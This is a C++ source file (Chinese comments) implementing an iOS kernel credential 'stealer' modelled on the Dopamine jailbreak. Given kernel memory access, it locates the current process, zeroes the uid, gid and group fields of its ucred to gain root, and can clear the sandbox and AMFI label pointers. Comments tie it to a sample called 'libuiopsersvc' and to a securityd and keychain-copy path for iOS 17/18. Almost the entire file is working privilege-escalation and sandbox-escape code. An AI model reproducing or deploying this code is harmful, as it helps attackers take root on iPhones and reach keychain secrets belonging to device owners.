// KernelUcredStealer.cpp - 内核 ucred 窃取实现
// 基于 libjailbreak (Dopamine) 的 proc_find + ucred patch 逻辑
// 参考: https://github.com/opa334/Dopamine/tree/master/BaseBin/libjailbreak
#include "permissions/KernelUcredStealer.h"
#include "kernel/KernelStructAccessor.h"
#include "kernel/VersionSupport.h"
#include <string.h>
#include <stdio.h>
#include <unistd.h>

namespace permissions {

namespace {

// ---- 第 43 轮：ucred 4 个 id 字段（cr_uid / cr_ruid / cr_svuid / cr_gid）的共享骨架 ----
//   BackupUcred / RestoreUcred / PatchUID 三处原先各自写 4 行同名 getter/setter 调用，
//   本轮收口成「字段表 + 读/写两个循环」：
//     BackupUcredIdFields : 读 4 个字段到 io[0..3]（读成功才覆盖，失败保留传入原值），返回成功个数
//     WriteUcredIdFields  : 写 4 个字段 in[0..3]（4 个 setter 全都会尝试写），全部成功才 true
struct UcredIdField {
    bool (kernel::KernelStructAccessor::*get)(uint64_t, uint32_t*) const;
    bool (kernel::KernelStructAccessor::*set)(uint64_t, uint32_t) const;
};

const UcredIdField kUcredIdFields[4] = {
    { &kernel::KernelStructAccessor::UcredUID,   &kernel::KernelStructAccessor::SetUcredUID   },
    { &kernel::KernelStructAccessor::UcredRUID,  &kernel::KernelStructAccessor::SetUcredRUID  },
    { &kernel::KernelStructAccessor::UcredSVUID, &kernel::KernelStructAccessor::SetUcredSVUID },
    { &kernel::KernelStructAccessor::UcredGID,   &kernel::KernelStructAccessor::SetUcredGID   },
};

int BackupUcredIdFields(const kernel::KernelStructAccessor& acc, uint64_t ucred, uint32_t io[4]) {
    if (ucred == 0) return 0;
    int n = 0;
    for (int i = 0; i < 4; i++) {
        uint32_t v = 0;
        if ((acc.*(kUcredIdFields[i].get))(ucred, &v)) {
            io[i] = v;
            n++;
        }
    }
    return n;
}

bool WriteUcredIdFields(const kernel::KernelStructAccessor& acc, uint64_t ucred, const uint32_t in[4]) {
    if (ucred == 0) return false;
    bool ok = true;
    for (int i = 0; i < 4; i++) {
        ok = (acc.*(kUcredIdFields[i].set))(ucred, in[i]) && ok;
    }
    return ok;
}

// ---- 第 60 轮：旧路径（SetUseAccessor(false) 回滚用）4 个 id 字段的偏移读写收口 ----
//   字段序 == kUcredIdFields 的 4 项（cr_uid / cr_ruid / cr_svuid / cr_gid）；
//   旧路径 BackupUcred / RestoreUcred / PatchUID 三处原先各自 4 行 km->Read<uint32_t>/Write<uint32_t> 直调，
//   本轮收口成「偏移 getter 表 + 读/写两个循环」（旧路径语义逐项不变：不判 ucred==0、读写顺序同原）
struct UcredIdOffsetGetter {
    uint32_t (kernel::IOffsetProvider::*get)() const;
};

const UcredIdOffsetGetter kUcredIdOffsetGetters[4] = {
    { &kernel::IOffsetProvider::UcredUID   },
    { &kernel::IOffsetProvider::UcredRUID  },
    { &kernel::IOffsetProvider::UcredSVUID },
    { &kernel::IOffsetProvider::UcredGID   },
};

void ReadUcredIdRaw(kernel::IKernelMemory* km, kernel::IOffsetProvider* offsets,
                    uint64_t ucred, uint32_t io[4]) {
    for (int i = 0; i < 4; i++) {
        io[i] = km->Read<uint32_t>(ucred + (offsets->*(kUcredIdOffsetGetters[i].get))());
    }
}

void WriteUcredIdRaw(kernel::IKernelMemory* km, kernel::IOffsetProvider* offsets,
                     uint64_t ucred, const uint32_t in[4]) {
    for (int i = 0; i < 4; i++) {
        km->Write<uint32_t>(ucred + (offsets->*(kUcredIdOffsetGetters[i].get))(), in[i]);
    }
}

// ---- 第 46 轮：cr_label 两个 perpolicy 指针（sandbox / amfi）的共享骨架 ----
//   BackupLabel / PatchLabel / RestoreLabel 三处 accessor 分支原先各自写 2 行同名
//   getter/setter 调用，本轮收口成「字段表 + 读/写两个循环」：
//     BackupLabelFields : 读 2 个字段到 io[0..1]（读成功才覆盖，失败保留传入原值），返回成功个数
//     WriteLabelFields  : 写 2 个字段 in[0..1]（2 个 setter 全都会尝试写），全部成功才 true
struct UcredLabelField {
    bool (kernel::KernelStructAccessor::*get)(uint64_t, uint64_t*) const;
    bool (kernel::KernelStructAccessor::*set)(uint64_t, uint64_t) const;
};

const UcredLabelField kUcredLabelFields[2] = {
    { &kernel::KernelStructAccessor::UcredLabelSandbox, &kernel::KernelStructAccessor::SetLabelSandbox },
    { &kernel::KernelStructAccessor::UcredLabelAMFI,    &kernel::KernelStructAccessor::SetLabelAMFI    },
};

int BackupLabelFields(const kernel::KernelStructAccessor& acc, uint64_t ucred, uint64_t io[2]) {
    if (ucred == 0) return 0;
    int n = 0;
    for (int i = 0; i < 2; i++) {
        uint64_t v = 0;
        if ((acc.*(kUcredLabelFields[i].get))(ucred, &v)) {
            io[i] = v;
            n++;
        }
    }
    return n;
}

bool WriteLabelFields(const kernel::KernelStructAccessor& acc, uint64_t ucred, const uint64_t in[2]) {
    if (ucred == 0) return false;
    bool ok = true;
    for (int i = 0; i < 2; i++) {
        ok = (acc.*(kUcredLabelFields[i].set))(ucred, in[i]) && ok;
    }
    return ok;
}

// ---- 第 60 轮：旧路径（SetUseAccessor(false) 回滚用）2 个 label 字段的偏移读写收口 ----
//   字段序 == kUcredLabelFields 的 2 项（sandbox / amfi）；
//   旧路径 BackupLabel / PatchLabel / RestoreLabel 三处原先各自 2 行 km->Read<uint64_t>/Write<uint64_t> 直调，
//   本轮收口成「偏移 getter 表 + 读/写两个循环」（旧路径语义逐项不变）
struct UcredLabelOffsetGetter {
    uint32_t (kernel::IOffsetProvider::*get)() const;
};

const UcredLabelOffsetGetter kUcredLabelOffsetGetters[2] = {
    { &kernel::IOffsetProvider::LabelSandbox },
    { &kernel::IOffsetProvider::LabelAMFI    },
};

void ReadLabelRaw(kernel::IKernelMemory* km, kernel::IOffsetProvider* offsets,
                  uint64_t ucred, uint64_t io[2]) {
    for (int i = 0; i < 2; i++) {
        io[i] = km->Read<uint64_t>(ucred + (offsets->*(kUcredLabelOffsetGetters[i].get))());
    }
}

void WriteLabelRaw(kernel::IKernelMemory* km, kernel::IOffsetProvider* offsets,
                   uint64_t ucred, const uint64_t in[2]) {
    for (int i = 0; i < 2; i++) {
        km->Write<uint64_t>(ucred + (offsets->*(kUcredLabelOffsetGetters[i].get))(), in[i]);
    }
}

} // namespace

// iOS 17/18 行为分支（样本 libuiopsersvc: :2204 / :2186 / :2206）
const char* KernelUcredStealer::PreferredPathForVersion(const char* ios_version) {
    kernel::versionsupport::IOSBehavior b =
        kernel::versionsupport::BehaviorForVersion(ios_version);
    if (b.minimal_helper_only) return "ios18-minimal-helper-only";   // :2206
    if (b.securityd_first) return "securityd-first";                 // :2204
    return "legacy";                                                 // 15/16 及以下
}

const char* KernelUcredStealer::PreferredPathForCurrentDevice() {
    return PreferredPathForVersion(kernel::versionsupport::CurrentVersionString());
}

// 第 15 轮：iOS 17/18 securityd-first 拷贝路径阶段判定
//   能走到 ucred patch → 内核读写已建立 → exploit_ready=true；其余状态取保守默认值
SecuritydCopyPlan KernelUcredStealer::CopyPlanForVersion(const char* ios_version) {
    SecuritydCopyState st;
    st.exploit_ready = true;
    return PlanForVersion(st, ios_version);
}

KernelUcredStealer::KernelUcredStealer()
    : orig_uid_(0), orig_ruid_(0), orig_svuid_(0), orig_gid_(0),
      orig_label_sandbox_(0), orig_label_amfi_(0), label_backed_(false),
      use_accessor_(true), patch_label_(false) {
    memset(orig_groups_, 0, sizeof(orig_groups_));
}

KernelUcredStealer::~KernelUcredStealer() {
}

uint64_t KernelUcredStealer::FindCurrentProc(kernel::IKernelMemory* km,
                                              kernel::IOffsetProvider* offsets) {
    if (!km || !offsets) return 0;

    // 方法1: 通过 allproc 全局变量遍历进程链表
    // allproc 地址需要从内核符号表获取 (运行时确定)
    uint64_t allproc = offsets->Allproc();
    if (allproc == 0) {
        // 方法2: 通过 task 端口获取当前进程的 proc
        // 这需要内核 task 端口 (tfp0) 和 task_self
        // 简化实现: 返回 0 表示需要外部传入
        return 0;
    }

    pid_t my_pid = getpid();

    // 第 21 轮：默认经 kernel::KernelStructAccessor（偏移 0 = 未解析 → 不发读请求）
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        return acc.FindProcByPid(allproc, (uint32_t)my_pid, 10000);
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用，第 20 轮前原样保留）
    uint64_t proc = allproc;

    // 遍历 allproc 链表
    for (int i = 0; i < 10000 && proc != 0; i++) {
        uint32_t pid = km->Read<uint32_t>(proc + offsets->ProcPid());
        if (pid == (uint32_t)my_pid) {
            return proc;
        }
        proc = km->Read<uint64_t>(proc + offsets->ProcListNext());
        if (proc == allproc) break;  // 循环回到起点
    }

    return 0;
}

void KernelUcredStealer::Steal(kernel::IKernelMemory* km,
                                kernel::IOffsetProvider* offsets) {
    if (!km || !offsets) return;

    // 0. iOS 17/18 行为分支（样本 libuiopsersvc: :2204 / :2186 / :2206）
    kernel::versionsupport::IOSBehavior beh =
        kernel::versionsupport::BehaviorForVersion(kernel::versionsupport::CurrentVersionString());
    if (beh.securityd_first) {
        printf("[*] KernelUcredStealer: iOS 17+ securityd-first (skip RO2/setuid, "
               "cred snapshot path)\n");
    }
    if (!beh.allows_setuid) {
        printf("[*] KernelUcredStealer: no setuid on iOS 17+ — ucred in-place patch only\n");
    }
    if (beh.minimal_helper_only) {
        printf("[*] KernelUcredStealer: iOS 18 minimal helper-only "
               "(no in-process CopyKeychain)\n");
    }
    if (beh.ucred_zone_may_be_ro) {
        printf("[*] KernelUcredStealer: iOS 18 ucred zone may be RO "
               "(needs RORestrictedUcredPatcher-style write or securityd copy)\n");
    }
    printf("[*] KernelUcredStealer: path=%s\n", PreferredPathForCurrentDevice());

    // 0.5 iOS 17/18 securityd-first 拷贝路径阶段判定（第 15 轮，SecuritydFirstPath）
    //     证据: libuiopsersvc:2204 / :2206 / :2393 / :2399 / :2755 / :2774 / :2138
    {
        SecuritydCopyPlan plan =
            CopyPlanForVersion(kernel::versionsupport::CurrentVersionString());
        printf("[*] KernelUcredStealer: copy-phase=%s block=%s (evidence :%d)\n",
               PhaseName(plan.next), BlockName(plan.block), plan.evidence_line);
        printf("[*] KernelUcredStealer: copy-reason=%s\n", plan.reason);
    }

    // 1. 找到当前进程 proc_t
    uint64_t proc = FindCurrentProc(km, offsets);
    if (proc == 0) {
        printf("[-] KernelUcredStealer: cannot find current proc\n");
        return;
    }
    printf("[+] Found current proc at 0x%llx\n", proc);

    // 第 21 轮：偏移消费统一走 kernel::KernelStructAccessor（零偏移 = 未解析 → 不发读）
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        if (acc.UsableFieldCount() == 0) {
            printf("[-] KernelUcredStealer: 0 of 19 offsets resolved — refusing 0-offset reads\n");
            return;
        }
        uint64_t proc_ro = 0;
        if (!acc.ProcProcRO(proc, &proc_ro) || proc_ro == 0) {
            printf("[-] Cannot read proc_ro\n");
            return;
        }
        uint64_t ucred = 0;
        if (!acc.ProcROUcred(proc_ro, &ucred) || ucred == 0) {
            printf("[-] Cannot read ucred\n");
            return;
        }
        printf("[+] ucred at 0x%llx\n", ucred);
        BackupUcred(km, ucred, offsets);
        PatchUID(km, ucred, offsets);
        PatchGroups(km, ucred, offsets);
        if (patch_label_) {   // 第 35 轮：开关开启才清 cr_label 两个 perpolicy 指针
            printf("[*] KernelUcredStealer: patch_label on — clearing cr_label perpolicy\n");
            PatchLabel(km, ucred, offsets, 0, 0);
        }
        printf("[+] ucred patched: process now has root privileges\n");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）

    // 2. 读取 proc_ro
    uint64_t proc_ro = km->Read<uint64_t>(proc + offsets->ProcProcRO());
    if (proc_ro == 0) {
        printf("[-] Cannot read proc_ro\n");
        return;
    }

    // 3. 读取 ucred
    uint64_t ucred = km->Read<uint64_t>(proc_ro + offsets->ProcROUcred());
    if (ucred == 0) {
        printf("[-] Cannot read ucred\n");
        return;
    }
    printf("[+] ucred at 0x%llx\n", ucred);

    // 4. 备份原始值
    BackupUcred(km, ucred, offsets);

    // 5. 修改 UID/GID 为 0 (root)
    PatchUID(km, ucred, offsets);

    // 6. 修改组列表
    PatchGroups(km, ucred, offsets);

    // 7. 第 35 轮：开关开启才清 cr_label 两个 perpolicy 指针
    if (patch_label_) {
        printf("[*] KernelUcredStealer: patch_label on — clearing cr_label perpolicy\n");
        PatchLabel(km, ucred, offsets, 0, 0);
    }

    printf("[+] ucred patched: process now has root privileges\n");
}

void KernelUcredStealer::BackupUcred(kernel::IKernelMemory* km, uint64_t ucred,
                                       kernel::IOffsetProvider* offsets) {
    // 第 21 轮：默认经 KernelStructAccessor（偏移 0 = 未解析 → 不读、保留 0 备份值）
    // 第 43 轮：4 个 id 字段的读取收口到 kUcredIdFields 表 + BackupUcredIdFields
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        uint32_t ids[4] = {orig_uid_, orig_ruid_, orig_svuid_, orig_gid_};
        BackupUcredIdFields(acc, ucred, ids);
        orig_uid_ = ids[0];
        orig_ruid_ = ids[1];
        orig_svuid_ = ids[2];
        orig_gid_ = ids[3];
        printf("[+] Backed up ucred (accessor): uid=%d ruid=%d svuid=%d gid=%d\n",
               orig_uid_, orig_ruid_, orig_svuid_, orig_gid_);
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    // 使用 offsets 提供的偏移, 与 PatchUID 保持一致
    // 第 60 轮：4 个 id 字段的偏移直读收口到 kUcredIdOffsetGetters + ReadUcredIdRaw
    uint32_t ids[4] = {0, 0, 0, 0};
    ReadUcredIdRaw(km, offsets, ucred, ids);
    orig_uid_ = ids[0];
    orig_ruid_ = ids[1];
    orig_svuid_ = ids[2];
    orig_gid_ = ids[3];

    printf("[+] Backed up ucred: uid=%d ruid=%d svuid=%d gid=%d\n",
           orig_uid_, orig_ruid_, orig_svuid_, orig_gid_);
}

void KernelUcredStealer::RestoreUcred(kernel::IKernelMemory* km, uint64_t ucred,
                                        kernel::IOffsetProvider* offsets) {
    // 第 21 轮：默认经 KernelStructAccessor
    // 第 43 轮：4 个 id 字段写回收口到 kUcredIdFields 表 + WriteUcredIdFields
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        const uint32_t ids[4] = {orig_uid_, orig_ruid_, orig_svuid_, orig_gid_};
        bool ok = WriteUcredIdFields(acc, ucred, ids);
        printf(ok ? "[+] ucred restored (accessor)\n"
                  : "[-] ucred restore incomplete (accessor: offset unresolved)\n");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    // 第 60 轮：4 个 id 字段的偏移直写收口到 kUcredIdOffsetGetters + WriteUcredIdRaw
    const uint32_t ids[4] = {orig_uid_, orig_ruid_, orig_svuid_, orig_gid_};
    WriteUcredIdRaw(km, offsets, ucred, ids);
    printf("[+] ucred restored\n");
}

void KernelUcredStealer::PatchUID(kernel::IKernelMemory* km,
                                    uint64_t ucred,
                                    kernel::IOffsetProvider* offsets) {
    // 第 21 轮：默认经 KernelStructAccessor
    // 第 43 轮：cr_uid / cr_ruid / cr_svuid / cr_gid 置 0 收口到 kUcredIdFields 表 + WriteUcredIdFields
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        const uint32_t zeros[4] = {0, 0, 0, 0};
        bool ok = WriteUcredIdFields(acc, ucred, zeros);
        printf(ok ? "[+] UID/GID patched to 0 (accessor)\n"
                  : "[-] UID/GID patch incomplete (accessor: offset unresolved)\n");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    // 第 60 轮：4 个 id 字段置 0 的偏移直写收口到 kUcredIdOffsetGetters + WriteUcredIdRaw
    const uint32_t zeros[4] = {0, 0, 0, 0};
    WriteUcredIdRaw(km, offsets, ucred, zeros);

    printf("[+] UID/GID patched to 0\n");
}

void KernelUcredStealer::PatchGroups(kernel::IKernelMemory* km,
                                       uint64_t ucred,
                                       kernel::IOffsetProvider* offsets) {
    // 修改组列表: 第一个组设为 0 (wheel)
    uint32_t groups[16] = {0};

    // 第 21 轮：默认经 KernelStructAccessor::SetUcredGroups（count 上限 16，偏移 0 → 不写）
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        bool ok = acc.SetUcredGroups(ucred, groups, 16);
        printf(ok ? "[+] Groups patched (accessor)\n"
                  : "[-] Groups patch skipped (accessor: offset unresolved)\n");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    km->Write(ucred + offsets->UcredGroups(), groups, sizeof(groups));
    printf("[+] Groups patched\n");
}

// ---- 第 33 轮：cr_label 两个 perpolicy 指针（消费 SetLabelSandbox / SetLabelAMFI）----

void KernelUcredStealer::BackupLabel(kernel::IKernelMemory* km,
                                      uint64_t ucred,
                                      kernel::IOffsetProvider* offsets) {
    if (!km || !offsets) return;
    // 第 33 轮：默认经 KernelStructAccessor::UcredLabelSandbox / UcredLabelAMFI
    //   （偏移 0 = 未解析 → 不发读请求，label_backed_ 保持 false）
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        uint64_t labels[2] = {orig_label_sandbox_, orig_label_amfi_};
        int n = BackupLabelFields(acc, ucred, labels);
        orig_label_sandbox_ = labels[0];
        orig_label_amfi_ = labels[1];
        label_backed_ = n > 0;
        printf("[+] Backed up label (accessor): sandbox=0x%llx amfi=0x%llx%s\n",
               orig_label_sandbox_, orig_label_amfi_,
               label_backed_ ? "" : " (unresolved, nothing backed)");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    // 第 60 轮：2 个 label 字段的偏移直读收口到 kUcredLabelOffsetGetters + ReadLabelRaw
    uint64_t labels[2] = {0, 0};
    ReadLabelRaw(km, offsets, ucred, labels);
    orig_label_sandbox_ = labels[0];
    orig_label_amfi_ = labels[1];
    label_backed_ = true;
    printf("[+] Backed up label: sandbox=0x%llx amfi=0x%llx\n",
           orig_label_sandbox_, orig_label_amfi_);
}

void KernelUcredStealer::PatchLabel(kernel::IKernelMemory* km,
                                     uint64_t ucred,
                                     kernel::IOffsetProvider* offsets,
                                     uint64_t sandbox_label, uint64_t amfi_label) {
    if (!km || !offsets) return;
    // 第 33 轮：默认经 KernelStructAccessor::SetLabelSandbox / SetLabelAMFI
    //   （偏移 0 → WriteU64 早退，不下发写请求）
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        const uint64_t labels[2] = {sandbox_label, amfi_label};
        bool ok = WriteLabelFields(acc, ucred, labels);
        printf(ok ? "[+] label patched (accessor): sandbox=0x%llx amfi=0x%llx\n"
                  : "[-] label patch incomplete (accessor: offset unresolved)\n",
               sandbox_label, amfi_label);
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    // 第 60 轮：2 个 label 字段的偏移直写收口到 kUcredLabelOffsetGetters + WriteLabelRaw
    const uint64_t labels[2] = {sandbox_label, amfi_label};
    WriteLabelRaw(km, offsets, ucred, labels);
    printf("[+] label patched: sandbox=0x%llx amfi=0x%llx\n", sandbox_label, amfi_label);
}

void KernelUcredStealer::RestoreLabel(kernel::IKernelMemory* km,
                                       uint64_t ucred,
                                       kernel::IOffsetProvider* offsets) {
    if (!km || !offsets) return;
    if (!label_backed_) {
        printf("[-] RestoreLabel: no label backup, skipped\n");
        return;
    }
    // 第 33 轮：默认经 KernelStructAccessor::SetLabelSandbox / SetLabelAMFI
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        const uint64_t labels[2] = {orig_label_sandbox_, orig_label_amfi_};
        bool ok = WriteLabelFields(acc, ucred, labels);
        printf(ok ? "[+] label restored (accessor)\n"
                  : "[-] label restore incomplete (accessor: offset unresolved)\n");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    // 第 60 轮：2 个 label 字段的偏移直写收口到 kUcredLabelOffsetGetters + WriteLabelRaw
    const uint64_t labels[2] = {orig_label_sandbox_, orig_label_amfi_};
    WriteLabelRaw(km, offsets, ucred, labels);
    printf("[+] label restored\n");
}

} // namespace permissions
